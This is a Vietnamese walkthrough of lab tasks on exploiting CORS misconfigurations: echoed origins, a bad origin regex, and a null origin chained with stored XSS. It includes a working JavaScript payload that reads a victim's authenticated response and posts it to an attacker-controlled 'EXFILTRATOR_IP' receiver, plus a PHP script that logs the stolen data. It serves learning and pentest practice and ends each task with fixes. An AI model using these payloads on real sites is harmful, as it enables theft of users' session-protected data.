}
```

Đoạn code trên triển khai chính sách CORS **lỗi**, vì nó **echo (trả lại) nguyên header `Origin`** từ request của client vào header `Access-Control-Allow-Origin` mà **không kiểm tra (validate)**. Attacker có thể dùng một origin như `http://evilcors.thm` và server sẽ trả lại đúng origin đó.

> *(Hình: Server echo the supplied origin)*

Để khai thác đoạn code trên, truy cập `http://exploit.evilcors.thm`. Exploit server đã có sẵn đoạn JavaScript thực hiện cross-origin request tới ứng dụng mục tiêu. Mã exploit mẫu nằm ở `http://corssop.thm/exploits/data_exfil.html`. Mã này dùng **`XMLHttpRequest`** để gửi request tới ứng dụng có lỗ hổng và xử lý response. Response sau khi xử lý sẽ được gửi về web server thông qua file **`receiver.php`**.

Trong mã exploit, đổi **target URL** thành `http://corssop.thm/arbitrary.php`.

Cũng đổi **URL của web server sẽ nhận dữ liệu bị đánh cắp**. Nếu dùng AttackBox, theo mẫu `ATTACKER_IP:81` vì Apache chạy ở **port 81**. Có thể đổi port nếu dùng máy riêng.

Sau khi cập nhật xong, bấm **Save**. Để kiểm tra exploit có hoạt động không, bấm **View exploit** — một tab mới mở ra chứa mã exploit đã lưu trên server.

Ở tab mới, mở **Developer tools > Network**. Sẽ có **hai kết nối XHR**: request thứ nhất gửi tới website mục tiêu, request thứ hai gửi tới server nhận dữ liệu.

Giờ có thể bấm **Send to victim** trên trang chủ của Exploit server.

> **Note:** Victim sẽ tự động truy cập trang độc hại chứa mã exploit thông qua `http://evilcors.thm`.

Để kiểm tra victim đã chạy mã exploit thành công chưa, xem log của exploit server bằng cách bấm **Logs**. Log sẽ có request từ IP `10.10.39.12` vì đó là IP của victim.

Ở server nhận dữ liệu (exfiltrator), bạn sẽ nhận được một **POST request** từ victim. POST này chứa **toàn bộ response trang web** của XHR request thứ nhất.

> **Note:** IP khác với hình trước vì victim được giả lập trong mạng nội bộ, nên kết nối ra ngoài dùng IP của máy thay vì IP victim.

Mở file **`data.txt`** nằm trong `/var/www/html` để xem dữ liệu bị đánh cắp.

Trong thực tế, nếu response của mục tiêu chứa dữ liệu nhạy cảm như thông tin người dùng, token, API token... JavaScript của bạn có thể bắt được và gửi về server do bạn kiểm soát.

---

### Cần làm gì trên máy bạn (setup server nhận dữ liệu)

> Task 6 chỉ là hướng dẫn setup/host. Phần dưới là những gì **máy của bạn** (exfiltrator server) cần để Task 7 chạy được. **Có — cần bật Apache2 + PHP**, vì `receiver.php` là file PHP và phải ghi `data.txt` vào `/var/www/html`.

**Vai trò các thành phần:**

| Thành phần | Ai host | Dùng để |
|---|---|---|
| `corssop.thm/arbitrary.php` | THM (máy mục tiêu) | Endpoint có lỗ hổng (echo Origin) |
| `exploit.evilcors.thm` / `evilcors.thm` | THM (exploit server) | Chứa `data_exfil.html`, nơi bấm "Send to victim" |
| **`receiver.php` + `data.txt`** | **MÁY BẠN** | Nhận POST chứa dữ liệu đánh cắp và ghi ra file |

**Các bước:**

1. **Bật Apache2 + PHP:**
   ```bash
   sudo systemctl start apache2
   php -v   # kiểm tra PHP
   # nếu thiếu: sudo apt install libapache2-mod-php && sudo systemctl restart apache2
   ```

2. **Kiểm tra port.** Apache mặc định nghe **port 80**, không phải 81.
   - Apache ở 80 → trong exploit dùng `ATTACKER_IP:80` (hoặc bỏ port).
   - Muốn dùng 81 cho giống bài → sửa `/etc/apache2/ports.conf` (`Listen 81`) + virtualhost → `sudo systemctl restart apache2`.
   ```bash
   sudo ss -ltnp | grep apache2   # xem port đang nghe
   ```

3. **Đặt `receiver.php` và cấp quyền ghi `data.txt`:**
   ```bash
   ls -l /var/www/html/receiver.php
   sudo touch /var/www/html/data.txt
   sudo chown www-data:www-data /var/www/html/data.txt
   ```
   Không cấp quyền → `receiver.php` không ghi được, `data.txt` sẽ rỗng dù POST có tới.

4. **Lấy IP VPN (tun0)** để điền vào exploit:
   ```bash
   ip a   # dùng IP của interface tun0 (thường 10.x.x.x), KHÔNG dùng IP LAN
   ```
   Victim nằm trong mạng THM → phải dùng IP tun0 thì nó mới gọi về được.

5. **Test receiver trước khi gửi victim:**
   ```bash
   curl -X POST http://127.0.0.1:81/receiver.php -d 'test=hello'
   cat /var/www/html/data.txt
   ```
   `data.txt` có nội dung → server nhận đã sẵn sàng.

---

### Những điều học được

- **Arbitrary Origin = echo Origin + `ACAC: true`** → cấu hình CORS nguy hiểm nhất: mọi origin đều đọc được response kèm cookie của nạn nhân.
- **Luồng khai thác hoàn chỉnh:**
  1. Victim (đang đăng nhập `corssop.thm`) mở `evilcors.thm` → chạy `data_exfil.html`.
  2. **XHR #1**: gọi `corssop.thm/arbitrary.php` với `withCredentials = true` → server echo Origin + `ACAC: true` → JS **đọc được** response.
  3. **XHR #2**: POST nội dung đó về `http://TUN0_IP:PORT/receiver.php` (máy bạn).
  4. `receiver.php` ghi vào `/var/www/html/data.txt`.
- **2 thứ phải sửa trong file exploit:** (a) target → `http://corssop.thm/arbitrary.php`; (b) URL exfiltrator → `http://TUN0_IP:PORT/receiver.php`. Rồi bấm **Save**.
- **Kiểm chứng:** Network tab phải thấy **2 XHR**; exploit server **Logs** thấy IP victim; `data.txt` có nội dung.

### Lưu ý

- **Vì sao đọc được response:** chỉ echo Origin thôi chưa đủ nguy hiểm cho dữ liệu cần đăng nhập — phải có **`Access-Control-Allow-Credentials: true`** thì request mới gửi cookie và JS mới đọc được response có xác thực. Code trong bài có cả hai → khai thác được.
- **IP victim đổi trong log là bình thường:** bài giải thích victim giả lập trong mạng nội bộ nên kết nối ra ngoài mang IP của máy gateway, không phải IP gốc `10.10.39.12`.
- **Nếu `data.txt` rỗng sau khi victim chạy**, kiểm tra theo thứ tự:
  - Quyền ghi của `www-data` trên `data.txt` (bước 3).
  - Port trong exploit có khớp port Apache đang nghe không.
  - Firewall: `sudo ufw status` — mở port trên tun0 nếu đang chặn.
  - Dùng đúng IP **tun0**, không phải IP LAN.
  - Apache có đang chạy không: `sudo systemctl status apache2`.
- **`XMLHttpRequest` vs `fetch`:** bài dùng XHR (`xhr.withCredentials = true`); viết bằng `fetch` thì tương đương là `fetch(url, { credentials: 'include' })`. Cả hai đều cần cookie mục tiêu là `SameSite=None; Secure` thì PoC mới chạy thật trên trình duyệt hiện đại.
- **Khác biệt với lab:** lab có victim tự động + cookie đã cấu hình sẵn để demo chạy được. Ngoài thực tế phải tự tìm endpoint thỏa: (1) echo Origin, (2) `ACAC: true`, (3) trả dữ liệu nhạy cảm, (4) cookie `SameSite=None`.

---

## Task 8 - Bad Regex in Origin

### Bản dịch

Khai thác **regex (regular expression) tồi** trong xử lý CORS origin là kỹ thuật lợi dụng các **mẫu regex triển khai kém** mà ứng dụng web dùng để kiểm tra origin trong CORS header. Ví dụ, dưới đây là code có lỗ hổng của `http://corssop.thm/badregex.php`:

```php
if (isset($_SERVER['HTTP_ORIGIN']) && preg_match('#corssop.thm#', $_SERVER['HTTP_ORIGIN'])) {
    header("Access-Control-Allow-Origin: ".$_SERVER['HTTP_ORIGIN']."");
    header('Access-Control-Allow-Credentials: true');
}
```

Code trên triển khai chính sách CORS **lỗi**, vì nó chấp nhận mọi domain **có chứa chuỗi `corssop.thm`**. Attacker có thể dùng một origin như `http://corssop.thm.evilcors.thm` — về mặt kỹ thuật vẫn **khớp mẫu regex**.

> *(Hình: supplied origin in the response)*

Có thể **tái sử dụng chính mã exploit** đã dùng ở Task 7. Chỉ cần đổi **target URL** thành `http://corssop.thm/badregex.php`. Mã exploit vượt qua được CORS vì nó được host tại `http://corssop.thm.evilcors.thm`.

Sau khi cập nhật, bấm **Save**. Để kiểm tra exploit hoạt động, bấm **View exploit** → tab mới mở ra chứa mã exploit đã lưu trên server.

Ở tab mới, mở **Developer tools > Network**. Sẽ có **hai kết nối XHR**: request thứ nhất gửi tới website mục tiêu (`badregex.php`), request thứ hai gửi tới server nhận dữ liệu.

Rồi gửi mã exploit cho victim bằng nút **Send to victim** trên trang chủ Exploit server.

> **Note:** Victim sẽ tự động vào trang chứa mã exploit. Nhưng ở kịch bản này, victim truy cập domain `http://corssop.thm.evilcors.thm` thay vì domain ở Task 7.

Kiểm tra log exploit server (nút **Logs**) → sẽ thấy request từ IP victim `10.10.39.12`. Ở server nhận dữ liệu (exfiltrator), bạn nhận được **POST request** chứa toàn bộ response trang web của XHR thứ nhất. Mở file text để xem dữ liệu bị đánh cắp.

---

### Khác Task 7 ở chỗ nào

Phần **máy bạn** (`receiver.php` + `data.txt`) **y hệt Task 7**, không cần đổi. Chỉ khác 2 điểm, đều ở **phía exploit server của THM**:

| | Task 7 (Arbitrary Origin) | Task 8 (Bad Regex) |
|---|---|---|
| Code server mục tiêu | Echo mọi Origin | `preg_match('#corssop.thm#', Origin)` rồi echo |
| Target URL trong exploit | `http://corssop.thm/arbitrary.php` | `http://corssop.thm/badregex.php` |
| Domain victim truy cập | `evilcors.thm` | `corssop.thm.evilcors.thm` (phải chứa chuỗi `corssop.thm` để khớp regex) |

**Cách làm:** đổi target trong exploit thành `http://corssop.thm/badregex.php` → **Save** → **Send to victim**. Exploit lọt qua vì domain `corssop.thm.evilcors.thm` **có chứa** chuỗi `corssop.thm` nên khớp `preg_match('#corssop.thm#', ...)`.

---

### ⚠️ Bẫy hay gặp: dán nhầm code vào `receiver.php`

**Triệu chứng:** đã bật Apache, chạy exploit nhưng `data.txt` vẫn **rỗng**, và khi `cat receiver.php` thấy nội dung là:

```php
if (isset($_SERVER['HTTP_ORIGIN']) && preg_match('#corssop.thm#', $_SERVER['HTTP_ORIGIN'])) {
    header("Access-Control-Allow-Origin: ".$_SERVER['HTTP_ORIGIN']."");
    header('Access-Control-Allow-Credentials: true');
}
```

**Nguyên nhân:** đây là code của **máy mục tiêu `badregex.php`** (bạn KHÔNG host nó). Nó chỉ đặt CORS header, **không ghi gì ra `data.txt`** → file rỗng là đúng. Ngoài ra còn **thiếu tag `<?php`** nên PHP không thực thi mà in code ra.

`receiver.php` trên máy bạn phải làm việc khác hẳn: **nhận POST từ victim và ghi ra `data.txt`**.

**`receiver.php` đúng:**

```php
<?php
// Nhận toàn bộ body POST (exploit gửi bằng xhr.send(responseText))
$data = file_get_contents('php://input');

// Dự phòng nếu exploit gửi theo dạng form field
if (empty($data) && !empty($_POST)) {
    $data = print_r($_POST, true);
}

// Ghi nối vào data.txt kèm thời gian + IP để dễ theo dõi
$log  = "===== " . date('Y-m-d H:i:s') . " from " . $_SERVER['REMOTE_ADDR'] . " =====\n";
$log .= $data . "\n\n";

file_put_contents(__DIR__ . '/data.txt', $log, FILE_APPEND);
?>
```

**Kiểm lại:**

```bash
# Cấp quyền ghi cho apache
sudo touch /var/www/html/data.txt
sudo chown www-data:www-data /var/www/html/data.txt

# Test cục bộ trước khi gửi victim
curl -X POST http://127.0.0.1:80/receiver.php -d 'test=hello'
cat /var/www/html/data.txt    # phải thấy "test=hello"
```

---

### Những điều học được

- **Lỗi regex = kiểm tra origin bằng chuỗi con, không neo `^...$` và không escape.** `preg_match('#corssop.thm#', ...)` chỉ hỏi *"origin có **chứa** `corssop.thm` không?"* → đủ loại origin độc hại lọt qua.
- **2 kiểu bypass regex này:**
  | Dạng origin | Vì sao khớp |
  |---|---|
  | `http://corssop.thm.evilcors.thm` | Chuỗi `corssop.thm` nằm ở **đầu** (subdomain của attacker) |
  | `http://evilcorssop.thm` / `http://corssop.thm.evil.com` | Chuỗi `corssop.thm` xuất hiện **bất kỳ đâu** |
  | `http://acorssopXthm.evil.com` | Dấu `.` không escape → khớp mọi ký tự |
- **Khai thác tái dùng y nguyên Task 7**, chỉ đổi target `arbitrary.php` → `badregex.php`. Hạ tầng nhận dữ liệu (`receiver.php` + `data.txt`) không đổi.
- **Regex đúng phải:** neo đầu-cuối `^...$`, escape dấu `.`, có cả scheme. Ví dụ: `#^https?://(www\.)?corssop\.thm$#`.

### Lưu ý

- **`data.txt` rỗng — thứ tự kiểm tra** (từ hay gặp nhất):
  1. **`receiver.php` có đúng code nhận dữ liệu không?** (bẫy ở trên — nguyên nhân phổ biến nhất) và có mở `<?php`.
  2. Quyền ghi của `www-data` trên `data.txt`.
  3. Port trong exploit khớp port Apache đang nghe (`sudo ss -ltnp | grep apache2`). Máy riêng thường là **80**, không phải **81** như AttackBox.
  4. Dùng đúng IP **tun0**, không phải IP LAN.
  5. Firewall `sudo ufw status`; Apache đang chạy `sudo systemctl status apache2`.
- **Phân biệt 3 file dễ nhầm:**
  | File | Host ở đâu | Nhiệm vụ |
  |---|---|---|
  | `badregex.php` | THM (`corssop.thm`) | Code có lỗ hổng — bạn chỉ tấn công, không sửa |
  | `data_exfil.html` | THM (exploit server) | Mã exploit chạy trong trình duyệt victim |
  | `receiver.php` | **Máy bạn** | Nhận POST → ghi `data.txt` |
- **Vì sao domain exploit phải là `corssop.thm.evilcors.thm`:** để header `Origin` mà trình duyệt victim tự gắn có chứa chuỗi `corssop.thm` → lọt `preg_match`. Nếu host ở `evilcors.thm` thuần như Task 7 thì Task 8 sẽ **không** qua được regex.
- **Thực tế regex kiểu này rất phổ biến** trong code CORS tự viết — luôn thử origin dạng `TARGET.attacker.com` và `attackerTARGET.com` khi pentest.

---

## Task 9 - Null Origin (XSS + CORS)

### Bản dịch

#### Vì sao lại có origin "null"?

Cho phép request từ origin `null` trong chính sách CORS nghe có vẻ vô lý, nhưng có những trường hợp cụ thể khiến điều này xảy ra, dù cố ý hay do cấu hình sai. Ví dụ:

- **File local & phát triển (development):** Khi dev test ứng dụng web cục bộ bằng URL `file:///` (mở file HTML trực tiếp trong trình duyệt không qua server), trình duyệt thường đặt origin là `null`. Lúc này dev có thể tạm cho phép origin `null` trong CORS để tiện test.
- **Sandboxed Iframe:** Ứng dụng dùng **iframe sandbox** (có thuộc tính `sandbox`) có thể gặp origin `null` nếu nội dung iframe đến từ domain khác. `null` là một biện pháp bảo mật trong môi trường bị giới hạn chặt.
- **Trường hợp đặc biệt:** Một số ứng dụng cần hỗ trợ tương tác từ môi trường không phải trình duyệt hoặc client bất thường không gửi origin chuẩn. Cho phép origin `null` có thể là cách "lách", dù **nói chung không được khuyến nghị** vì lý do bảo mật.

#### Khai thác Null Origin

So với các kỹ thuật trước, khai thác lỗ hổng null origin lợi dụng tình huống ứng dụng **tin nhầm origin `null`** của request. Điều này xảy ra khi chính sách CORS bị cấu hình sai để chấp nhận request từ origin `null`. Ví dụ, code có lỗ hổng của `http://corssop.thm/null.php`:

```php
<?php
header('Access-Control-Allow-Origin: null');
header('Access-Control-Allow-Credentials: true');
?>
```

Origin `null` thường xuất hiện khi trang HTML được tải cục bộ qua giao thức `file:///` hoặc **bên trong một iframe**. Để khai thác, attacker tạo một trang web độc hại chứa **iframe** với JavaScript thực hiện cross-origin request tới ứng dụng mục tiêu.

#### XSS + CORS

Có thể dùng ứng dụng có lỗ hổng tại `http://corssop.thm/xss.php` để **kết hợp (chain) XSS với CORS**. Ứng dụng này nhận JavaScript/HTML rồi **lưu vào database**. Nghĩa là bạn inject được code vào ứng dụng, và khi victim truy cập, payload sẽ **thực thi**.

Dưới đây là mã exploit mẫu để đánh cắp dữ liệu từ `null.php` bằng session của victim. Nhớ đổi biến `EXFILTRATOR_IP` thành IP của bạn:

```html
<div style="margin: 10px 20px 20px; word-wrap: break-word; text-align: center;">
    <iframe id="exploitFrame" style="display:none;"></iframe>
    <textarea id="load" style="width: 1183px; height: 305px;"></textarea>
</div>

<script>
    // JavaScript cho exploit, điều chỉnh để nhúng vào data URL
    var exploitCode = `
      <script>
        function exploit() {
          var xhttp = new XMLHttpRequest();
          xhttp.open("GET", "http://corssop.thm/null.php", true);
          xhttp.withCredentials = true;
          xhttp.onreadystatechange = function() {
            if (this.readyState == 4 && this.status == 200) {
              var exfiltrate = function(data) {
                var xhr = new XMLHttpRequest();
                xhr.open("POST", "http://EXFILTRATOR_IP/receiver.php", true);
                xhr.withCredentials = true;
                var body = data;
                var aBody = new Uint8Array(body.length);
                for (var i = 0; i < aBody.length; i++)
                  aBody[i] = body.charCodeAt(i);
                xhr.send(new Blob([aBody]));
              };
              exfiltrate(this.responseText);
            }
          };
          xhttp.send();
        }
        exploit();
      <\/script>
    `;

    // Mã hoá exploit để dùng trong data URL
    var encodedExploit = btoa(exploitCode);

    // Đặt src của iframe thành data URL chứa exploit
    document.getElementById('exploitFrame').src = 'data:text/html;base64,' + encodedExploit;
</script>
```

Payload XSS thực thi khi victim tương tác với exploit (ví dụ vào link hoặc xem trang độc hại).

Mở **Developer tools > Network** → có **hai kết nối XHR**: request thứ nhất tới mục tiêu (`null.php`), request thứ hai tới server nhận dữ liệu.

Vì chính sách CORS của server bị cấu hình sai để tin origin `null`, nó sẽ trả về header `Access-Control-Allow-Origin: null`. Như hình trong bài:
- Domain là `corssop.thm`.
- Origin là `null` vì request xuất phát từ **iframe** (chạy trong data URL).

Victim tự động truy cập `xss.php` **mỗi phút**, nên sau khi lưu exploit, bạn sẽ nhận POST request chứa **flag** từ victim. Mở `data.txt` trong `/var/www/html` để xem dữ liệu đánh cắp.

---

### Cách khai thác tạo origin `null`

Điểm then chốt: exploit được nhúng trong một **`data:text/html;base64,...` URL** đặt làm `src` của iframe. Trang chạy từ `data:` URL luôn có **origin = `null`** → khớp `Access-Control-Allow-Origin: null` mà server trả về.

```
xss.php (lưu payload)
   └─> iframe#exploitFrame src = data:text/html;base64,<exploit>   ← origin = null
          └─ XHR #1: GET http://corssop.thm/null.php  (withCredentials=true)
                 server trả ACAO: null + ACAC: true  → JS đọc được response
          └─ XHR #2: POST http://EXFILTRATOR_IP/receiver.php  (gửi data về máy bạn)
```

**Khác với các task trước:** đây là **chain 2 lỗ hổng** — dùng **XSS** (ở `xss.php`) để *đưa* và *chạy* payload trong phiên của victim, rồi payload khai thác **CORS null origin** (ở `null.php`) để đọc dữ liệu. Task 7/8 chỉ cần host trang độc hại; Task 9 không cần host trang riêng vì payload chạy ngay trong chính ứng dụng mục tiêu.

---

### Cần làm gì trên máy bạn

Hạ tầng nhận dữ liệu **y hệt Task 7/8** — vẫn là `receiver.php` + `data.txt` trên Apache của bạn, **không đổi**.

#### `receiver.php` — một bản dùng chung cho cả Task 7, 8, 9

```php
<?php
// Đọc toàn bộ body thô của POST — chạy cho cả data dạng text lẫn Blob/binary
$data = file_get_contents('php://input');

// Dự phòng: nếu exploit gửi theo dạng form field thay vì body thô
if ($data === '' && !empty($_POST)) {
    $data = print_r($_POST, true);
}

// Ghi NỐI vào data.txt, kèm thời gian + IP để dễ theo dõi
$log  = "===== " . date('Y-m-d H:i:s') . " from " . $_SERVER['REMOTE_ADDR'] . " =====\n";
$log .= $data . "\n\n";

file_put_contents(__DIR__ . '/data.txt', $log, FILE_APPEND);
?>
```

**Giải thích từng dòng — vì sao phải viết như vậy:**

| Chi tiết | Lý do |
|---|---|
| **Phải có `<?php ... ?>`** | Thiếu tag mở → PHP coi cả file là text và **in code ra** thay vì chạy → `data.txt` không bao giờ được ghi. Đây chính là bẫy đã gặp ở Task 8. |
| **`file_get_contents('php://input')`** (KHÔNG dùng `$_POST`) | Payload Task 9 gửi dữ liệu bằng **`Blob` / `Uint8Array` (binary)**, không phải `application/x-www-form-urlencoded`. PHP **chỉ** tự điền `$_POST` cho form data → với Blob thì `$_POST` **rỗng**. `php://input` đọc **body thô**, nên bắt được mọi kiểu gửi (text của Task 7/8 lẫn binary của Task 9). |
| **Nhánh dự phòng `$_POST`** | Một số biến thể exploit vẫn gửi dạng form field → giữ nhánh này cho chắc, dùng chung không phải sửa qua lại giữa các task. |
| **`FILE_APPEND`** | Ghi **nối** chứ không ghi đè → victim gửi nhiều lần (Task 9 victim ghé mỗi phút) vẫn giữ lại tất cả, không mất lần trước. |
| **Kèm thời gian + `REMOTE_ADDR`** | Dễ phân biệt dữ liệu của lần nào / từ IP nào (hữu ích vì IP victim có thể khác do mạng nội bộ — xem Task 7). |
| **`__DIR__ . '/data.txt'`** | Dùng đường dẫn tuyệt đối tới thư mục chứa script → luôn ghi đúng `/var/www/html/data.txt` dù Apache gọi từ context nào, tránh ghi nhầm chỗ hoặc lỗi quyền. |

#### Đặt file, cấp quyền, test

```bash
# 1. Đặt receiver.php vào /var/www/html rồi dán code trên
sudo nano /var/www/html/receiver.php

# 2. Tạo data.txt + cho apache (www-data) quyền ghi
sudo touch /var/www/html/data.txt
sudo chown www-data:www-data /var/www/html/data.txt
sudo systemctl start apache2

# 3. Test cả 2 kiểu gửi TRƯỚC khi gửi victim
curl -X POST http://127.0.0.1/receiver.php -d 'test=hello'              # kiểu text (Task 7/8)
curl -X POST http://127.0.0.1/receiver.php --data-binary 'binary-123'   # kiểu binary (Task 9)
cat /var/www/html/data.txt    # phải thấy cả 2 dòng test
```

#### Các bước còn lại phía exploit

1. **Đổi `EXFILTRATOR_IP`** trong payload thành **IP tun0** của bạn (lấy bằng `ip a`; kèm port nếu Apache không ở 80, ví dụ `10.x.x.x:80`).
2. **Paste payload vào ô input của `xss.php`** và lưu.
3. Victim tự ghé `xss.php` **mỗi phút** → chờ tối đa ~1 phút rồi `cat /var/www/html/data.txt` xem flag.

---

### Những điều học được

- **Chain XSS + CORS:** XSS đưa payload chạy trong phiên victim; CORS null origin cho payload **đọc được** dữ liệu cross-origin kèm cookie → lấy flag. Hai lỗ hổng lẻ ghép lại thành tấn công đọc dữ liệu hoàn chỉnh.
- **`data:` URL luôn có origin `null`** — đây là cách ổn định nhất để tạo request mang `Origin: null` (ổn định hơn `file://`, vì trình duyệt có thể host nó, không cần file trên máy victim).
- **Vì sao gửi bằng `Blob`/`Uint8Array`:** để gửi **dữ liệu nhị phân nguyên vẹn** (response có thể chứa ký tự đặc biệt). Đây là một **simple request** (POST, không custom header) nên không kích hoạt preflight.
- **`null.php` không cần kiểm tra gì** — nó cứng nhắc trả `ACAO: null` + `ACAC: true` cho mọi request → bất kỳ ai tạo được origin `null` đều khai thác được.
- **Luồng:** `xss.php` (XSS lưu payload) → iframe `data:` URL (origin null) → XHR GET `null.php` (đọc data) → XHR POST `receiver.php` (máy bạn).

### Lưu ý

- **`receiver.php` của payload này nhận binary** → **bắt buộc** dùng `php://input`, đừng dựa vào `$_POST` (sẽ rỗng vì body là Blob, không phải `application/x-www-form-urlencoded`).
- **Vì sao `null` nguy hiểm:** nhiều dev tưởng `ACAO: null` là "an toàn/không cho ai", nhưng thực ra `null` là **một giá trị origin cụ thể** mà attacker **tự tạo ra được** qua `data:` URL hay iframe sandbox → coi như mở cửa cho mọi người.
- **Nhắc lại cái bẫy `receiver.php`:** nếu `data.txt` rỗng, kiểm tra trước tiên là `receiver.php` có đúng code nhận dữ liệu + mở `<?php` không (xem Task 8). Payload binary dễ khiến người ta quên đổi `$_POST` sang `php://input`.
- **`SameSite` cookie:** lab cố tình cấu hình cookie để demo chạy; thực tế, cookie session phải là `SameSite=None; Secure` thì XHR cross-origin mới gửi kèm được. Nếu không, dù CORS sai vẫn không lấy được dữ liệu cần đăng nhập.
- **Phòng chống:** **không bao giờ** đưa `null` vào `Access-Control-Allow-Origin`; vá XSS (encode output, CSP) để cắt mắt xích đầu của chain; dùng allowlist origin tường minh thay vì hardcode `null`.
